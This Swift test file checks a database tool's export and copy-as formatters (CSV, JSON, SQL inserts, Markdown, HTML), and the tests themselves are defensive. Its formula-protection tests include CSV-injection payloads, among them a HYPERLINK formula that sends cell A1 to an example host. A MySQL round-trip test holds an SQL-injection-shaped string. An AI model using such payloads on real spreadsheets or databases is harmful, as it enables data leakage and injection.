import BerryDriverKit
import BerryDriverMySQL
import BerryDriverTestKit
import Foundation
import Testing

@testable import BerryCore

@Suite("ExportEngine & ClipboardFormatter")
struct ExportEngineTests {
    private let columns = [
        ColumnMeta(name: "id", declaredType: "INTEGER"),
        ColumnMeta(name: "name", declaredType: "TEXT"),
        ColumnMeta(name: "note", declaredType: "TEXT"),
    ]
    private let rows: [[BerryValue]] = [
        [.int(1), .text("an"), .null],
        [.int(2), .text("has,comma"), .text("quote \" and\nnewline")],
        [.int(3), .text(""), .double(2.5)],
    ]

    private func tempURL(_ ext: String) -> URL {
        URL(fileURLWithPath: NSTemporaryDirectory())
            .appendingPathComponent("berrydb-export-\(UUID().uuidString).\(ext)")
    }

    @Test func csvEscapesAndDistinguishesNull() async throws {
        let url = tempURL("csv")
        defer { try? FileManager.default.removeItem(at: url) }
        let count = try await ExportEngine.export(columns: columns, rows: rows, to: url, format: .csv())
        #expect(count == 3)

        let content = try String(contentsOf: url, encoding: .utf8)
        let lines = content.split(separator: "\n", omittingEmptySubsequences: false)
        #expect(lines[0] == "id,name,note")
        // NULL → empty unquoted; empty string → quoted "".
        #expect(lines[1] == "1,an,")
        #expect(lines[2] == "2,\"has,comma\",\"quote \"\" and")
        #expect(content.contains("quote \"\" and"))   // escaped quote survived
        #expect(lines.contains { $0.hasPrefix("3,\"\",") })
    }

    @Test func tsvUsesTabDelimiter() async throws {
        let url = tempURL("tsv")
        defer { try? FileManager.default.removeItem(at: url) }
        _ = try await ExportEngine.export(
            columns: columns, rows: rows, to: url, format: .csv(delimiter: "\t")
        )
        let content = try String(contentsOf: url, encoding: .utf8)
        #expect(content.split(separator: "\n")[0] == "id\tname\tnote")
    }

    @Test func utf16ExportStartsWithBOMAndDecodes() async throws {
        let url = tempURL("csv")
        defer { try? FileManager.default.removeItem(at: url) }
        _ = try await ExportEngine.export(
            columns: columns, rows: rows, to: url, format: .csv(encoding: .utf16)
        )
        let data = try Data(contentsOf: url)
        // Single UTF-16 LE BOM at the very start, then decodable content.
        #expect(Array(data.prefix(2)) == [0xFF, 0xFE])
        let decoded = try #require(String(data: data, encoding: .utf16))
        #expect(decoded.contains("id,name,note"))
        // The BOM must appear exactly once, not per row.
        #expect(!decoded.dropFirst().contains("\u{FEFF}"))
    }

    @Test func jsonArrayRoundTripsThroughFoundation() async throws {
        let url = tempURL("json")
        defer { try? FileManager.default.removeItem(at: url) }
        _ = try await ExportEngine.export(columns: columns, rows: rows, to: url, format: .jsonArray)

        let data = try Data(contentsOf: url)
        let parsed = try JSONSerialization.jsonObject(with: data) as? [[String: Any]]
        let objects = try #require(parsed)
        #expect(objects.count == 3)
        #expect(objects[0]["id"] as? Int == 1)
        #expect(objects[0]["note"] is NSNull)
        #expect(objects[1]["name"] as? String == "has,comma")
        #expect(objects[2]["note"] as? Double == 2.5)
    }

    @Test func ndjsonWritesOneObjectPerLine() async throws {
        let url = tempURL("ndjson")
        defer { try? FileManager.default.removeItem(at: url) }
        _ = try await ExportEngine.export(columns: columns, rows: rows, to: url, format: .ndjson)

        let content = try String(contentsOf: url, encoding: .utf8)
        let lines = content.split(separator: "\n")
        #expect(lines.count == 3)
        for line in lines {
            #expect((try? JSONSerialization.jsonObject(with: Data(line.utf8))) != nil)
        }
    }

    @Test func emptyResultStillProducesValidFiles() async throws {
        let url = tempURL("json")
        defer { try? FileManager.default.removeItem(at: url) }
        let count = try await ExportEngine.export(columns: columns, rows: [], to: url, format: .jsonArray)
        #expect(count == 0)
        let parsed = try JSONSerialization.jsonObject(with: Data(contentsOf: url)) as? [Any]
        #expect(parsed?.isEmpty == true)
    }

 // MARK: copy-as

    @Test func sqlInsertsUseDialectLiterals() {
        let sql = ClipboardFormatter.sqlInserts(
            table: TableRef(name: "users"),
            columns: columns,
            rows: [[.int(1), .text("O'Brien"), .null]],
            dialect: TestSQLDialect()
        )
        #expect(sql == #"INSERT INTO "users" ("id", "name", "note") VALUES"#
            + "\n(1, 'O''Brien', NULL);")
    }

 // MARK: SQL export

    @Test func sqlExportBatchesRowsIntoMultiRowInserts() async throws {
        let url = tempURL("sql")
        defer { try? FileManager.default.removeItem(at: url) }
        let count = try await ExportEngine.export(
            columns: columns, rows: rows, to: url,
            format: .sqlInsert(table: TableRef(name: "t"), dialect: TestSQLDialect(), batchSize: 2)
        )
        #expect(count == 3)

        let content = try String(contentsOf: url, encoding: .utf8)
        // 3 rows at batchSize 2 → two INSERT statements.
        #expect(content.components(separatedBy: "INSERT INTO").count - 1 == 2)
        #expect(content.contains(#"INSERT INTO "t" ("id", "name", "note") VALUES"#))
        // Literals escaped through the dialect; NULL preserved.
        #expect(content.contains("'has,comma'"))
        #expect(content.contains("NULL"))
        #expect(content.hasSuffix(";\n"))
    }

    @Test func sqlExportEndsAStatementWithLongValuesEarly() async throws {
        let url = tempURL("sql")
        defer { try? FileManager.default.removeItem(at: url) }
        let long = BerryValue.text(String(repeating: "a", count: SQLInsertRowEncoder.batchByteLimit / 2))
        try await ExportEngine.export(
            columns: [ColumnMeta(name: "v", declaredType: "text")], rows: [[long], [long], [long]], to: url,
            format: .sqlInsert(table: TableRef(name: "t"), dialect: TestSQLDialect(), batchSize: 100)
        )
        let content = try String(contentsOf: url, encoding: .utf8)
        #expect(content.components(separatedBy: "INSERT INTO").count - 1 == 2)
    }

    @Test func sqlExportEmitsDDLHeaderWhenProvided() async throws {
        let url = tempURL("sql")
        defer { try? FileManager.default.removeItem(at: url) }
        _ = try await ExportEngine.export(
            columns: columns, rows: [[.int(1), .text("a"), .null]], to: url,
            format: .sqlInsert(
                table: TableRef(name: "t"), dialect: TestSQLDialect(),
                batchSize: 100, ddlHeader: "CREATE TABLE \"t\" (\"id\" INTEGER);"
            )
        )
        let content = try String(contentsOf: url, encoding: .utf8)
        #expect(content.hasPrefix("CREATE TABLE \"t\""))
        #expect(content.contains("INSERT INTO \"t\""))
    }

    @Test func tableDesignFromDetailReconstructsCreate() throws {
        let detail = TableDetail(
            ref: TableRef(name: "users"),
            columns: [
                ColumnInfo(name: "id", declaredType: "INTEGER", isNullable: false, defaultValue: nil, isPrimaryKey: true),
                ColumnInfo(name: "name", declaredType: "TEXT", isNullable: true, defaultValue: nil, isPrimaryKey: false),
            ],
            indexes: [IndexInfo(name: "idx_name", isUnique: false, columns: ["name"])],
            foreignKeys: []
        )
        let sql = try TableDesign(detail: detail).statements(driver: .sqlite, dialect: TestSQLDialect())
        #expect(sql[0].contains(#"CREATE TABLE "users""#))
        #expect(sql[0].contains(#""id" INTEGER NOT NULL"#))
        #expect(sql[0].contains(#"PRIMARY KEY ("id")"#))
        #expect(sql[1] == #"CREATE INDEX "idx_name" ON "users" ("name")"#)
    }

    @Test func markdownEscapesPipes() {
        let markdown = ClipboardFormatter.markdown(
            columns: columns,
            rows: [[.int(1), .text("a|b"), .null]]
        )
        let lines = markdown.split(separator: "\n")
        #expect(lines[0] == "| id | name | note |")
        #expect(lines[1] == "|---|---|---|")
        #expect(lines[2] == #"| 1 | a\|b | NULL |"#)
    }

    /// Each value is shown as it is where Markdown is read, and an ordinary
    /// one is not changed.
    @Test(arguments: [
        ("snake_case_name", "snake_case_name"), ("_id, _name", "_id, _name"), ("count(*)", "count(*)"), ("a < b", "a < b"),
        ("2 * 3 * 4", "2 * 3 * 4"), ("https://example.com/a_b?x=1&y=2", "https://example.com/a_b?x=1&y=2"),
        (#"C:\Users"#, #"C:\Users"#), ("[1, 2]", "[1, 2]"), ("it`s", "it`s"),
        ("a<b>c", #"a\<b>c"#), ("</p>", #"\</p>"#), ("*a* b", #"\*a\* b"#), ("__init__", #"\_\_init\_\_"#),
        ("sum(*) - count(*)", #"sum(\*) - count(\*)"#), ("`a`.`b`", #"\`a\`.\`b\`"#), ("~~a~~", #"\~\~a\~\~"#),
        ("[a](b)", #"[a\](b)"#), ("&lt;", #"\&lt;"#), (#"\d\."#, #"\d\\."#), (#"a\|b"#, #"a\\\|b"#),
        ("a\r\nb\rc\nd", "a b c d"), ("ấ_ầ_ẩ", "ấ_ầ_ẩ"),
    ])
    func markdownShowsAValueAsItIs(value: String, cell: String) {
        let copied = ClipboardFormatter.markdown(columns: [ColumnMeta(name: value, declaredType: "")], rows: [[.text(value)]])
        #expect(copied == "| \(cell) |\n|---|\n| \(cell) |")
    }

    @Test func csvClipboardMatchesFileEncoding() {
        let csv = ClipboardFormatter.csv(columns: columns, rows: [[.int(9), .text("x"), .null]])
        #expect(csv == "id,name,note\n9,x,\n")
    }

    /// A date is written as the ISO date it holds, with no time or offset,
    /// in every export format.
    @Test func dateValueExportsAsISODate() async throws {
        let dateColumns = [ColumnMeta(name: "day", declaredType: "date")]
        let dateRows: [[BerryValue]] = [[.date(DateComponents(year: 2024, month: 2, day: 29))]]
        let csv = tempURL("csv"), json = tempURL("json"), sql = tempURL("sql")
        defer { for url in [csv, json, sql] { try? FileManager.default.removeItem(at: url) } }
        _ = try await ExportEngine.export(columns: dateColumns, rows: dateRows, to: csv, format: .csv())
        _ = try await ExportEngine.export(columns: dateColumns, rows: dateRows, to: json, format: .jsonArray)
        _ = try await ExportEngine.export(
            columns: dateColumns, rows: dateRows, to: sql,
            format: .sqlInsert(table: TableRef(name: "t"), dialect: TestSQLDialect(), batchSize: 10)
        )
        #expect(try String(contentsOf: csv, encoding: .utf8).contains("2024-02-29\n"))
        #expect(try String(contentsOf: json, encoding: .utf8).contains(#""day":"2024-02-29""#))
        #expect(try String(contentsOf: sql, encoding: .utf8).contains("('2024-02-29')"))
    }

    /// An SQL export to MySQL writes a value with a backslash in the form
    /// every `sql_mode` reads back unchanged, and the script reader splits
    /// the file back into one statement per batch.
    @Test func mysqlInsertExportRoundTripsBackslash() async throws {
        let url = tempURL("sql")
        defer { try? FileManager.default.removeItem(at: url) }
        let values: [[BerryValue]] = [[.int(1), .text(#"x\"#), .text(", (SELECT 1)) -- ")]]
        _ = try await ExportEngine.export(
            columns: columns, rows: values, to: url,
            format: .sqlInsert(table: TableRef(name: "t"), dialect: MySQLDriver.dialect, batchSize: 10)
        )
        let content = try String(contentsOf: url, encoding: .utf8)
        #expect(content == "INSERT INTO `t` (`id`, `name`, `note`) VALUES\n  (1, _utf8mb4 X'785c', ', (SELECT 1)) -- ');\n")
        var statements: [String] = []
        for try await statement in SQLStreamReader.statements(from: url, syntax: .mysql) {
            statements.append(statement.sql)
        }
        #expect(statements.count == 1)
        #expect(statements.first?.contains(", ', (SELECT 1)) -- ')") == true)
    }

    // MARK: - Formula protection

    private let textColumn = [ColumnMeta(name: "value", declaredType: "TEXT")]

    /// Exports one value per row without a header and returns the records.
    /// No value passed here holds a line break, so every record is one line.
    private func exportedLines(
        _ values: [BerryValue], delimiter: String = ",", protection: Bool = true
    ) async throws -> [String] {
        let url = tempURL("csv")
        defer { try? FileManager.default.removeItem(at: url) }
        _ = try await ExportEngine.export(
            columns: textColumn, rows: values.map { [$0] }, to: url,
            format: .csv(delimiter: delimiter, header: false, formulaProtection: protection)
        )
        let content = try String(contentsOf: url, encoding: .utf8)
        return content.split(separator: "\n", omittingEmptySubsequences: false).dropLast().map(String.init)
    }

    /// A spreadsheet reads a cell that starts with `=`, `+`, `-` or `@` as a
    /// formula (https://owasp.org/www-community/attacks/CSV_Injection).
    @Test(arguments: [",", "\t"])
    func csvPrefixesFormulaLeadingText(delimiter: String) async throws {
        let lines = try await exportedLines([
            .text(#"=HYPERLINK("https://example.com/?"&A1,"x")"#),
            .text("+1+1"),
            .text("-2+3"),
            .text("@SUM(A1:A2)"),
            .json("=1"),
        ], delimiter: delimiter)
        #expect(lines == [
            #""'=HYPERLINK(""https://example.com/?""&A1,""x"")""#,
            #""'+1+1""#,
            #""'-2+3""#,
            #""'@SUM(A1:A2)""#,
            #""'=1""#,
        ])
    }

    /// Tab, CR and LF are on the OWASP list too: some spreadsheets skip them
    /// before looking for a formula character.
    @Test func csvProtectsLeadingTabAndLineBreaks() async throws {
        let url = tempURL("csv")
        defer { try? FileManager.default.removeItem(at: url) }
        _ = try await ExportEngine.export(
            columns: textColumn, rows: [[.text("\t=1")], [.text("\r=1")], [.text("\n=1")]], to: url,
            format: .csv(header: false)
        )
        let content = try String(contentsOf: url, encoding: .utf8)
        #expect(content == "\"'\t=1\"\n\"'\r=1\"\n\"'\n=1\"\n")
    }

    /// A spreadsheet reads the first code point, so a formula character
    /// joined to a combining mark or a variation selector, which Swift
    /// counts as one other `Character`, is protected too.
    @Test func csvProtectsFormulaCharacterJoinedToAMark() async throws {
        let lines = try await exportedLines([.text("=\u{FE0F}1+1"), .text("-\u{301}x"), .text("'@\u{200D}y")])
        #expect(lines == ["\"'=\u{FE0F}1+1\"", "\"'-\u{301}x\"", "\"''@\u{200D}y\""])
        for value in ["=\u{FE0F}1+1", "'@\u{200D}y"] {
            #expect(CSVFormulaProtection.unprotect(CSVFormulaProtection.protect(value)) == value)
        }
    }

    @Test func csvLeavesNegativeNumbersAlone() async throws {
        let lines = try await exportedLines([.int(-5), .double(-2.5), .decimal("-3.10"), .decimal("-1E+5")])
        #expect(lines == ["-5", "-2.5", "-3.10", "-1E+5"])
        // A decimal is kept as the driver's text; one that is not a number
        // is protected like any other text.
        #expect(try await exportedLines([.decimal("=1+1")]) == [#""'=1+1""#])
    }

    /// The fullwidth forms U+FF1D, U+FF0B, U+FF0D and U+FF20 are protected
    /// as well: a spreadsheet that normalizes input reads them as their
    /// ASCII counterparts.
    @Test func csvProtectsFullWidthEquals() async throws {
        let lines = try await exportedLines([.text("＝1+1"), .text("＋1"), .text("－1"), .text("＠SUM(A1)")])
        #expect(lines == [#""'＝1+1""#, #""'＋1""#, #""'－1""#, #""'＠SUM(A1)""#])
    }

    @Test func csvLeavesOrdinaryTextAlone() async throws {
        let lines = try await exportedLines([.text("a=b"), .text("1-2"), .text("x@y.z"), .text(" =1"), .text("'plain")])
        #expect(lines == ["a=b", "1-2", "x@y.z", " =1", "'plain"])
    }

    /// A value that already starts with apostrophes before a formula
    /// character gets one more, so removing exactly one apostrophe from a
    /// protected cell always gives the original value back.
    @Test func csvEscapesTextThatLooksProtected() async throws {
        let lines = try await exportedLines([.text("'=1"), .text("''-x")])
        #expect(lines == [#""''=1""#, #""'''-x""#])
        for value in ["=1", "'=1", "''-x", "'plain", "plain", "-", "'", "＝1", "\t=1"] {
            #expect(CSVFormulaProtection.unprotect(CSVFormulaProtection.protect(value)) == value, "\(value)")
        }
    }

    /// Column names come from whoever created the table, so the header row
    /// is protected like the data.
    @Test func csvProtectsTheHeaderRow() async throws {
        let url = tempURL("csv")
        defer { try? FileManager.default.removeItem(at: url) }
        _ = try await ExportEngine.export(
            columns: [ColumnMeta(name: "=cmd", declaredType: "TEXT")], rows: [], to: url, format: .csv()
        )
        #expect(try String(contentsOf: url, encoding: .utf8) == "\"'=cmd\"\n")
    }

    @Test func protectionOffWritesRaw() async throws {
        let lines = try await exportedLines([.text("=1+1"), .text("-x"), .text("＝1"), .text("'=1")], protection: false)
        #expect(lines == ["=1+1", "-x", "＝1", "'=1"])
    }

    @Test func clipboardCSVIsProtected() {
        let csv = ClipboardFormatter.csv(columns: columns, rows: [[.int(-1), .text("=1+1"), .null]])
        #expect(csv == "id,name,note\n-1,\"'=1+1\",\n")
    }

    // MARK: - Values that are shown shortened

    /// 256 different bytes, four times what the grid shows of a value.
    private static let longBytes = Data((0...255).map { UInt8($0) })
    private static let longHex = "0x" + longBytes.map { String(format: "%02x", $0) }.joined()

    /// The grid shows the first 64 bytes of a binary value and the type of a
    /// value no driver decodes; a file holds every byte of both.
    @Test(arguments: [",", "\t"])
    func csvWritesBinaryValuesWhole(delimiter: String) async throws {
        let lines = try await exportedLines([
            .bytes(Self.longBytes), .bytes(Self.longBytes.prefix(64)), .bytes(Data()),
            .unknown(raw: Self.longBytes, typeName: "geometry"), .unknown(raw: Data([0x01, 0xAB]), typeName: "interval"),
        ], delimiter: delimiter)
        #expect(lines == [Self.longHex, String(Self.longHex.prefix(130)), "0x", Self.longHex, "0x01ab"])
    }

    @Test func utf16CSVWritesBinaryValuesWhole() async throws {
        let url = tempURL("csv")
        defer { try? FileManager.default.removeItem(at: url) }
        _ = try await ExportEngine.export(
            columns: textColumn, rows: [[.bytes(Self.longBytes)]], to: url, format: .csv(encoding: .utf16)
        )
        let content = try #require(String(data: try Data(contentsOf: url), encoding: .utf16))
        #expect(content == "value\n\(Self.longHex)\n")
    }

    @Test func clipboardCSVHoldsBinaryValuesWhole() {
        let csv = ClipboardFormatter.csv(
            columns: columns, rows: [[.int(1), .bytes(Self.longBytes), .unknown(raw: Self.longBytes, typeName: "x")]]
        )
        #expect(csv == "id,name,note\n1,\(Self.longHex),\(Self.longHex)\n")
    }

    /// Microseconds are kept, and a time stored with milliseconds is written
    /// with those and not one less: 0.123 s is a little under 123 ms as a
    /// `Double` near 2024.
    @Test func timestampsKeepTheirFraction() async throws {
        let whole = 1_710_113_400.0
        let times: [BerryValue] = [0, 0.123, 0.123456, 0.000001, 0.9999999].map {
            .timestamp(Date(timeIntervalSince1970: whole + $0), hasTimezone: true)
        }
        let texts = [
            "2024-03-10T23:30:00.000Z", "2024-03-10T23:30:00.123Z", "2024-03-10T23:30:00.123456Z",
            "2024-03-10T23:30:00.000001Z", "2024-03-10T23:30:01.000Z",
        ]
        #expect(try await exportedLines(times) == texts)
        #expect(times.map { JSONValueEncoding.scalar($0) } == texts.map { "\"\($0)\"" })
    }

    /// `Z` would say that it is a time in UTC.
    @Test func aTimeWithoutAZoneIsWrittenWithoutOne() async throws {
        let time = BerryValue.timestamp(Date(timeIntervalSince1970: 1_710_113_400.5), hasTimezone: false)
        let text = "2024-03-10T23:30:00.500"
        #expect(try await exportedLines([time]) == [text])
        #expect(JSONValueEncoding.scalar(time) == "\"\(text)\"")
        let copied = ClipboardFormatter.markdown(columns: textColumn, rows: [[time]])
        #expect(copied.contains(text) && !copied.contains(text + "Z"))
    }

    @Test func htmlEscapesNamesAndValues() {
        let text = #"<a href="x">Tom & Jerry's</a> &amp;"#
        let escaped = "&lt;a href=&quot;x&quot;&gt;Tom &amp; Jerry&#39;s&lt;/a&gt; &amp;amp;"
        let html = ClipboardFormatter.html(columns: [ColumnMeta(name: text, declaredType: "")], rows: [[.text(text)]])
        #expect(html.contains("<th>\(escaped)</th>"))
        #expect(html.contains("<td>\(escaped)</td>"))
    }

    @Test func htmlDistinguishesNull() {
        let html = ClipboardFormatter.html(columns: columns, rows: [[.null, .text(""), .text("NULL")]])
        #expect(html.contains("<tr><td><i>NULL</i></td><td></td><td>NULL</td></tr>"))
    }

    @Test func htmlKeepsLineBreaks() {
        let html = ClipboardFormatter.html(
            columns: [ColumnMeta(name: "a\nb", declaredType: "")], rows: [[.text("1\r\n2\r3\n4")]])
        #expect(html.contains("<th>a<br>b</th>"))
        #expect(html.contains("<td>1<br>2<br>3<br>4</td>"))
    }

    @Test func htmlIsProtectedAgainstFormulas() {
        let html = ClipboardFormatter.html(
            columns: [ColumnMeta(name: "=x", declaredType: ""), ColumnMeta(name: "n", declaredType: "")],
            rows: [[.text("=1+1"), .int(-5)]])
        #expect(html.contains("<tr><th>&#39;=x</th><th>n</th></tr>"))
        #expect(html.contains("<tr><td>&#39;=1+1</td><td>-5</td></tr>"))
    }

    @Test func htmlOfNoRowsIsTheHeader() {
        let html = ClipboardFormatter.html(columns: columns, rows: [])
        #expect(html.contains("<tr><th>id</th><th>name</th><th>note</th></tr>"))
        #expect(html.hasSuffix("<tbody>\n</tbody>\n</table>"))
    }
}
